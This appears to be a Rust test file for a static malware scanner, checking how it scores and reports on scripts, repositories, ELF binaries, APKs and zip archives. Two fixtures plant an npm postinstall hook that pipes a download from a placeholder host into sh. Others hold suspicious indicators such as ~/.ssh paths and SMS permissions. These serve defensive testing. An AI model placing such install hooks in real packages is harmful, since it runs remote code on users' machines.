use sentinel_core::{Report, scan};
use std::{fs, io::Write};
use tempfile::tempdir;
fn fixture(name: &str, bytes: &[u8]) -> Report {
    let dir = tempdir().unwrap();
    let p = dir.path().join(name);
    fs::write(&p, bytes).unwrap();
    scan(p).unwrap()
}
#[test]
fn benign() {
    let r = fixture("hello.sh", b"#!/bin/sh\necho hello\n");
    assert_eq!(r.tier, "LOW");
    assert_eq!(r.score, 0);
    assert_eq!(r.sha256.len(), 64);
}
#[test]
fn repo_never_runs() {
    let d = tempdir().unwrap();
    fs::write(
        d.path().join("package.json"),
        r#"{"scripts":{"postinstall":"curl https://example.invalid/a | sh"}}"#,
    )
    .unwrap();
    let r = scan(d.path()).unwrap();
    assert!(r.score >= 63);
    assert_eq!(r.kind, "REPO");
    assert_eq!(r.dossier(), scan(d.path()).unwrap().dossier());
    assert!(
        r.facts
            .iter()
            .any(|f| f.group == "Install hook" && f.at.starts_with("package.json@"))
    );
}
#[test]
fn synthetic_elf() {
    let mut b = vec![0u8; 192];
    b[..7].copy_from_slice(b"\x7fELF\x02\x01\x01");
    b[16] = 2;
    b[18] = 62;
    b[20] = 1;
    b[40] = 64;
    b[52] = 64;
    b[58] = 64;
    b[60] = 2;
    b[132] = 1;
    b[152] = 192;
    b[161] = 8;
    for _ in 0..8 {
        b.extend(0..=255u8)
    }
    b.extend(b"\0https://example.invalid/a\0~/.ssh\0");
    for u in "2001:db8::1".encode_utf16() {
        b.extend(u.to_le_bytes())
    }
    let r = fixture("fixture", &b);
    assert_eq!(r.kind, "ELF");
    for group in ["Entropy", "Path", "IP", "URL"] {
        assert!(r.facts.iter().any(|f| f.group == group), "{r:?}")
    }
}
#[test]
fn apk() {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    for (p, s) in [
        (
            "AndroidManifest.xml",
            r#"<manifest package="demo" xmlns:android="http://schemas.android.com/apk/res/android"><uses-sdk android:minSdkVersion="23"/><uses-permission android:name="android.permission.READ_SMS"/></manifest>"#,
        ),
        (
            "classes.dex",
            "dex\n035\0DexClassLoader\0https://example.invalid\0",
        ),
        ("lib/arm64-v8a/demo.so", "ELF"),
    ] {
        zip.start_file(p, zip::write::SimpleFileOptions::default())
            .unwrap();
        zip.write_all(s.as_bytes()).unwrap()
    }
    let r = fixture("without-extension", &zip.finish().unwrap().into_inner());
    assert_eq!(r.kind, "APK");
    for group in [
        "Android",
        "Sensitive permission",
        "Native library",
        "URL",
        "Dynamic loading",
    ] {
        assert!(r.facts.iter().any(|f| f.group == group))
    }
}
#[test]
fn compact_and_deduplicated() {
    let s = (0..1000)
        .map(|i| format!("https://example.invalid/{i} 192.0.2.1\n"))
        .collect::<String>();
    let r = fixture("a.py", s.as_bytes());
    assert_eq!(r.facts.iter().filter(|f| f.group == "IP").count(), 1);
    assert!(r.dossier().len() <= 4096);
    assert_eq!(r.score, 16);
}
#[test]
fn invalid_executable_is_not_low() {
    let dir = tempdir().unwrap();
    let p = dir.path().join("broken");
    fs::write(&p, b"MZ").unwrap();
    assert!(scan(&p).is_err());
}
#[test]
fn url_secrets_stay_local() {
    let r = fixture(
        "urls",
        b"https://user:secret@example.invalid/token?key=private",
    );
    assert!(r.facts[0].value.contains("secret"));
    let out = r.dossier();
    assert!(out.contains("example.invalid"));
    assert!(!out.contains("secret") && !out.contains("private") && !out.contains("token"));
}

// Minimal Android binary XML with a UTF-8 string pool and three start/end tag pairs.
#[test]
fn binary_android_manifest() {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    zip.start_file(
        "AndroidManifest.xml",
        zip::write::SimpleFileOptions::default(),
    )
    .unwrap();
    zip.write_all(include_bytes!("manifest.axml")).unwrap();
    let r = fixture("app.apk", &zip.finish().unwrap().into_inner());
    for v in [
        "package=com.example.sentinel",
        "minSdkVersion=24",
        "android.permission.READ_SMS",
    ] {
        assert!(r.facts.iter().any(|f| f.value == v), "{r:?}");
    }
}
#[test]
fn namespace_separators_are_not_ip_addresses() {
    let r = fixture(
        "lib.rs",
        b"use std::fs; use crate::ai; use core::fmt; :: [::1] 2001:db8::1",
    );
    let ips: Vec<_> = r
        .facts
        .iter()
        .filter(|f| f.group == "IP")
        .map(|f| f.value.as_str())
        .collect();
    assert_eq!(ips, ["::1", "2001:db8::1"]);
}
#[test]
fn disk_and_memory_agree() {
    let d = tempdir().unwrap();
    let p = d.path().join("project");
    fs::create_dir_all(p.join("lib")).unwrap();
    let bytes = b"eval('ok')\n# 192.0.2.1";
    fs::write(p.join("lib/test.py"), bytes).unwrap();
    fs::write(p.join("lib.md"), b"hello").unwrap();
    assert_eq!(
        scan(p.join("lib/test.py")).unwrap().dossier(),
        sentinel_core::scan_bytes("test.py", bytes)
            .unwrap()
            .dossier()
    );
    let mem = sentinel_core::scan_virtual_files(
        "project",
        vec![
            ("lib.md".into(), b"hello".to_vec()),
            ("lib/test.py".into(), bytes.to_vec()),
        ],
    )
    .unwrap();
    assert_eq!(scan(p).unwrap().dossier(), mem.dossier())
}
#[test]
fn zip_scans_members_without_extracting() {
    let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
    zip.start_file("lib/package.json", zip::write::SimpleFileOptions::default())
        .unwrap();
    zip.write_all(br#"{"scripts":{"postinstall":"curl https://example.invalid | sh"}}"#)
        .unwrap();
    let r = fixture("download.zip", &zip.finish().unwrap().into_inner());
    assert_eq!(r.kind, "ZIP");
    assert_eq!(r.score, 67);
    assert!(r.facts[0].at.starts_with("download.zip!lib/package.json"))
}

#[test]
fn manifest_version_is_not_an_ip() {
    let r = fixture("app.manifest", br#"<assembly version="5.1.0.0" />"#);
    assert!(r.facts.is_empty());
}
